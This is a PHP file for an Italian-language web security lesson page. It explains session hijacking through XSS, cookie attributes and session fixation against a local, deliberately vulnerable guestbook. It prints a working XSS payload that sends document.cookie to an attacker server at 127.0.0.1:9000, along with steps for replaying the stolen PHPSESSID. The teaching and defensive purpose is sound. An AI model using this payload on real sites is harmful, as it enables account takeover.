<?php require 'db.php';
$payload = "<script>new Image().src='http://127.0.0.1:9000/ruba.php?c='+encodeURIComponent(document.cookie)</script>";
pagina('Spiegazione: furto del cookie di sessione', "
<p><b>In breve.</b> HTTP non ha memoria: dopo il login il server riconosce l'utente solo dal cookie di sessione
(<code>PHPSESSID</code>). Chi possiede quel valore <b>è</b> l'utente, senza bisogno della password.
Se il cookie è leggibile da JavaScript, un XSS basta per rubarlo (<i>session hijacking</i>).</p>
<div class='attori'><span>Vittima: alice</span><span>Sito con XSS: <a href='guestbook.php'>guestbook</a></span><span>Attaccante: <code>127.0.0.1:9000/ruba.php</code></span></div>
<p class='nota'>Servono i due server: <code>php -S localhost:8000</code> nella cartella <code>php</code> e
<code>php -S 127.0.0.1:9000 -t attaccante</code> nella cartella principale.</p>

<h2>1. Il punto debole</h2>
<p>Di default PHP crea il cookie di sessione senza <code>HttpOnly</code>, quindi è visibile in <code>document.cookie</code>.
Lo vedi nella pagina <a href='cookie_sessione.php'>cookie di sessione</a>. Il guestbook vulnerabile stampa i commenti senza escaping:
qualunque <code>&lt;script&gt;</code> pubblicato viene eseguito nel browser di chi legge.</p>

<h2>2. Il codice dell'attaccante</h2>
<p>Il commento da pubblicare nel guestbook. Crea un'immagine invisibile il cui indirizzo contiene il cookie:
il browser lo &laquo;scarica&raquo; e così lo consegna al server dell'attaccante.</p>
<pre>" . e($payload) . "</pre>
<p>Dall'altra parte, <code>ruba.php</code> scrive tutto quello che riceve in un file:</p>
" . codice('../attaccante/ruba.php', 'ruba') . "

<h2>3. L'attacco passo per passo</h2>
<ol class='passi att'>
<li>Apri una finestra normale, fai il <a href='login_sicuro.php'>login</a> come alice e annota l'id in
<a href='cookie_sessione.php'>cookie_sessione.php</a>.</li>
<li>Nel <a href='guestbook.php'>guestbook vulnerabile</a> pubblica il commento qui sopra (nome a piacere). Non si vede nulla di strano.</li>
<li>Ogni visitatore collegato che apre il guestbook invia il suo cookie. Apri il
<a href='http://127.0.0.1:9000/ruba.php'>registro dell'attaccante</a>: c'è una riga con <code>PHPSESSID=...</code>.</li>
<li>Ora fai l'attaccante: apri una finestra anonima (o un altro browser) su <code>http://localhost:8000</code>.
Non sei collegato.</li>
<li>Strumenti per sviluppatori (F12) &rarr; Application/Archiviazione &rarr; Cookie &rarr; <code>localhost:8000</code>:
crea o modifica <code>PHPSESSID</code> incollando il valore rubato. In alternativa, nella console:
<code>document.cookie = 'PHPSESSID=valore-rubato'</code>.</li>
<li>Ricarica l'indice: risulti collegato come alice, senza aver mai digitato la sua password.</li>
</ol>

<h2>4. La difesa: gli attributi del cookie</h2>
" . codice('db.php', 'cookie') . "
<ul>
<li><code>HttpOnly</code>: il cookie viaggia nelle richieste HTTP ma <b>non compare in <code>document.cookie</code></b>. L'XSS non può più leggerlo.</li>
<li><code>Secure</code>: il cookie viene inviato solo su HTTPS, quindi non passa mai in chiaro sulla rete (Wi-Fi pubblico, proxy...).
In locale siamo in HTTP, perciò qui resta spento.</li>
<li><code>SameSite=Lax</code>: il cookie non viene allegato alle POST che partono da altri siti (vedi <a href='spiega_csrf.php'>CSRF</a>).</li>
</ul>
<p>In produzione si mettono nel <code>php.ini</code>: <code>session.cookie_httponly=1</code>, <code>session.cookie_secure=1</code>,
<code>session.cookie_samesite=Lax</code>, <code>session.use_strict_mode=1</code>.</p>
<p>Nella demo il cambio di attributi richiede un nuovo <code>Set-Cookie</code>, quindi la pagina rigenera l'id di sessione:</p>
" . codice('cookie_sessione.php', 'toggle') . "
<ol class='passi'>
<li>In <a href='cookie_sessione.php'>cookie_sessione.php</a> clicca &laquo;attiva HttpOnly + SameSite=Lax&raquo;:
<code>document.cookie</code> non mostra più <code>PHPSESSID</code>, anche se il server continua a riconoscerti.</li>
<li>Riapri il <a href='guestbook.php'>guestbook</a>: lo script parte ancora (l'XSS c'è sempre), ma nel registro arriva solo
<code>c=</code> senza il cookie di sessione.</li>
</ol>
<p class='nota'><code>HttpOnly</code> limita i danni ma non ripara l'XSS: lo script può ancora fare richieste a nome dell'utente
dalla sua pagina. La difesa principale resta l'escaping in output (<a href='guestbook.php?safe=1'>guestbook sicuro</a>).</p>

<h2>5. Session fixation e <code>session_regenerate_id()</code></h2>
<p>L'attacco opposto: invece di rubare l'id, l'attaccante <b>lo sceglie</b> e lo fa usare alla vittima
(per esempio con un link o un XSS che esegue <code>document.cookie='PHPSESSID=scelto-io'</code>). Se dopo il login l'id resta lo stesso,
l'attaccante conosce già l'id della sessione autenticata.</p>
" . codice('login_sicuro.php', 'login') . "
<ol class='passi'>
<li>Fai il <a href='logout.php'>logout</a>, apri <a href='cookie_sessione.php'>cookie_sessione.php</a> e annota l'id.</li>
<li>Fai il <a href='login_sicuro.php'>login sicuro</a> e torna su <a href='cookie_sessione.php'>cookie_sessione.php</a>: l'id è cambiato.
Quello vecchio, eventualmente noto all'attaccante, non vale più (<code>true</code> cancella la vecchia sessione).</li>
</ol>

<h2>Da ricordare</h2>
<ul>
<li>Il cookie di sessione vale quanto la password: <code>HttpOnly</code>, <code>Secure</code>, <code>SameSite</code>.</li>
<li><code>session_regenerate_id(true)</code> dopo il login e a ogni cambio di privilegi.</li>
<li>Sessioni con scadenza, e logout che le distrugge davvero sul server (<code>session_destroy()</code>).</li>
</ul>");
